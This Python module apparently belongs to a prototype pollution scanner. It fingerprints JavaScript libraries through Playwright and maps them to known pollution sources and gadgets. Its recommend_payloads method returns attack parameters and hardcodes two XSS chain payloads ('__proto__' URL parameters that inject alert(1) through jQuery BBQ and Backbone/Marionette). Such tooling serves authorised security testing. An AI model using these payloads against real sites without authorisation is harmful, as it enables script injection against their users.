"""
Detector
--------
Library fingerprinting module.
Runs the library_probe.js script in a Playwright page and maps
detected libraries to their known PP sources and gadgets.
"""

from __future__ import annotations

import json
from dataclasses import dataclass, field
from pathlib import Path

from playwright.async_api import Page

_SCRIPTS_DIR  = Path(__file__).parent.parent / "browser_scripts"
_DATA_DIR     = Path(__file__).parent.parent / "payloads"

_PROBE_SCRIPT = (_SCRIPTS_DIR / "library_probe.js").read_text()


# ── Result dataclass ──────────────────────────────────────────────────────────

@dataclass
class DetectionResult:
    url:               str
    detected_libraries: dict[str, dict]  = field(default_factory=dict)
    pp_source_ids:     list[str]         = field(default_factory=list)   # vulnerable parsers found
    gadget_ids:        list[str]         = field(default_factory=list)   # gadget libs found
    all_scripts:       list[str]         = field(default_factory=list)
    library_count:     int               = 0
    waf:               str | None        = None
    error:             str | None        = None

    @property
    def has_pp_source(self) -> bool:
        return bool(self.pp_source_ids)

    @property
    def has_gadget(self) -> bool:
        return bool(self.gadget_ids)

    @property
    def is_exploitable(self) -> bool:
        return self.has_pp_source and self.has_gadget

    def summary(self) -> str:
        lines = [f"Libraries detected: {self.library_count}"]
        if self.pp_source_ids:
            lines.append(f"PP sources:  {', '.join(self.pp_source_ids)}")
        if self.gadget_ids:
            lines.append(f"Gadgets:     {', '.join(self.gadget_ids)}")
        if self.is_exploitable:
            lines.append("STATUS: EXPLOITABLE CHAIN POSSIBLE")
        return "\n".join(lines)


# ── Library → source / gadget mapping ────────────────────────────────────────

# Maps the probe key (as returned by library_probe.js) to pp_sources.json ids.
# jQuery plugins are handled separately below via sub-feature checks.
_PROBE_KEY_TO_PP_SOURCE: dict[str, list[str]] = {
    # jQuery is NOT mapped here — its plugins need individual sub-feature checks
    "backbone":    ["backbone-query-parameters"],
    "mootools":    ["mootools-more"],
    "aurelia":     ["aurelia-path"],
    "canjs":       ["canjs-deparam"],
    "yui":         ["yui3-querystring"],
    "hubspot":     ["hubspot-tracking"],
    "swiftype":    ["swiftype-site-search"],
    "purl":        ["purl"],
    "arg_js":      ["arg-js"],
    "davis":       ["davis-js"],
}

# Script URL patterns → PP source IDs (for bundled/renamed plugins)
_SCRIPT_URL_TO_PP_SOURCE: list[tuple[str, str]] = [
    ("jquery.bbq",        "jquery-bbq"),
    ("jquery-bbq",        "jquery-bbq"),
    ("jquery.deparam",    "jquery-deparam"),
    ("jquery-deparam",    "jquery-deparam"),
    ("jquery.parsequery", "jquery-parseparam"),
    ("jquery-parseparam", "jquery-parseparam"),
    ("jquery.query",      "jquery-query-object"),
    ("backbone.queryparams", "backbone-query-parameters"),
    ("backbone-query",    "backbone-query-parameters"),
    ("purl",              "purl"),
    ("arg.js",            "arg.js"),
    ("can.deparam",       "canjs-deparam"),
    ("aurelia-path",      "aurelia-path"),
]

# Maps probe key to gadgets.json ids
_PROBE_KEY_TO_GADGET: dict[str, list[str]] = {
    "jquery":                  ["jquery"],
    "vue":                     ["vue"],
    "lodash":                  ["lodash"],
    "sanitize_html":           ["sanitize-html"],
    "dompurify":               ["dompurify"],
    "js_xss":                  ["js-xss"],
    "knockout":                ["knockout"],
    "zepto":                   ["zepto"],
    "backbone":                ["marionette-backbone"],
    "segment":                 ["segment-analytics"],
    "google_analytics":        ["google-analytics"],
    "google_tag_manager":      ["google-tag-manager"],
    "tealium":                 ["tealium-utag"],
    "adobe_dtm":               ["adobe-dtm"],
    "boomerang":               ["akamai-boomerang"],
    "recaptcha":               ["recaptcha"],
    "hcaptcha":                ["hcaptcha"],
    "wistia":                  ["wistia"],
    "embedly":                 ["embedly"],
    "popper":                  ["popper"],
    "i18next":                 ["i18next"],
    "demandbase":              ["demandbase"],
    "closure":                 ["google-closure"],
    "scriptaculous":           ["scriptaculous"],
    "sprint":                  ["sprint"],
    "twitter_uwt":             ["twitter-uwt"],
    "pendo":                   ["pendo-agent"],
}


# ── Detector class ────────────────────────────────────────────────────────────

class LibraryDetector:
    """Fingerprints loaded JavaScript libraries on a page."""

    async def detect(self, page: Page, url: str = "") -> DetectionResult:
        result = DetectionResult(url=url)

        try:
            raw = await page.evaluate(_PROBE_SCRIPT)
        except Exception as exc:
            result.error = str(exc)
            return result

        if not isinstance(raw, dict):
            result.error = f"Unexpected probe result type: {type(raw)}"
            return result

        detected = raw.get("detected_libraries", {})
        result.detected_libraries = detected
        result.all_scripts        = raw.get("all_scripts", [])
        result.library_count      = raw.get("library_count", 0)

        # Map to source / gadget IDs
        pp_sources:  set[str] = set()
        gadget_ids:  set[str] = set()

        for probe_key, probe_info in detected.items():
            # Generic probe key → PP source mapping (non-jQuery)
            for src in _PROBE_KEY_TO_PP_SOURCE.get(probe_key, []):
                pp_sources.add(src)
            for gad in _PROBE_KEY_TO_GADGET.get(probe_key, []):
                gadget_ids.add(gad)

        # ── jQuery plugin sub-feature checks ─────────────────────────────────
        # Only flag specific jQuery PP-source plugins when the probe confirms they're loaded.
        # This prevents the false positive of "jQuery loaded → all jQuery plugins present".
        if "jquery" in detected:
            jq = detected["jquery"]
            if jq.get("has_bbq"):
                pp_sources.add("jquery-bbq")
            if jq.get("has_deparam"):
                pp_sources.add("jquery-deparam")
            if jq.get("has_query"):
                pp_sources.add("jquery-query-object")
            if jq.get("has_parseparam"):
                pp_sources.add("jquery-parseparam")
            # jQuery itself is always a potential gadget host
            gadget_ids.add("jquery")

        # ── Script URL pattern matching ───────────────────────────────────────
        # Catch plugins bundled/minified under non-standard names or loaded
        # separately without exposing a window.* variable.
        for script_url in result.all_scripts:
            url_lower = script_url.lower()

            # jQuery plugin scripts
            for pattern, src_id in _SCRIPT_URL_TO_PP_SOURCE:
                if pattern in url_lower:
                    pp_sources.add(src_id)

            # Gadget scripts (non-jQuery)
            for probe_key in _PROBE_KEY_TO_GADGET:
                slug = probe_key.replace("_", "-")
                if slug in url_lower or probe_key in url_lower:
                    for gad in _PROBE_KEY_TO_GADGET.get(probe_key, []):
                        gadget_ids.add(gad)

        result.pp_source_ids = sorted(pp_sources)
        result.gadget_ids    = sorted(gadget_ids)

        return result

    def recommend_payloads(self, detection: DetectionResult) -> dict[str, list[str]]:
        """
        Given a detection result, return recommended payload params grouped by category.
        """
        recommendations: dict[str, list[str]] = {
            "pp_sources": [],
            "gadgets":    [],
            "chains":     [],
        }

        if detection.pp_source_ids:
            pp_data = json.loads((_DATA_DIR / "pp_sources.json").read_text())
            for src in pp_data:
                if src["id"] in detection.pp_source_ids:
                    for p in src.get("payloads", []):
                        recommendations["pp_sources"].append(p["param"])

        if detection.gadget_ids:
            gadget_data = json.loads((_DATA_DIR / "gadgets.json").read_text())
            for g in gadget_data:
                if g["id"] in detection.gadget_ids:
                    for gadget in g.get("gadgets", []):
                        recommendations["gadgets"].append(
                            f"{gadget['payload_param']}={gadget.get('payload_value', '')}"
                        )

        if detection.is_exploitable:
            # Suggest the most dangerous known chains
            if "jquery-bbq" in detection.pp_source_ids and "jquery" in detection.gadget_ids:
                recommendations["chains"].append(
                    "jQuery BBQ + jQuery $.ajax: "
                    "?__proto__[url][]=data:,alert(1)//&__proto__[dataType]=script"
                )
            if "backbone-query-parameters" in detection.pp_source_ids and "marionette-backbone" in detection.gadget_ids:
                recommendations["chains"].append(
                    "Backbone QP + Marionette View: "
                    "?__proto__[tagName]=img&__proto__[onerror][]=alert(1)"
                )

        return recommendations
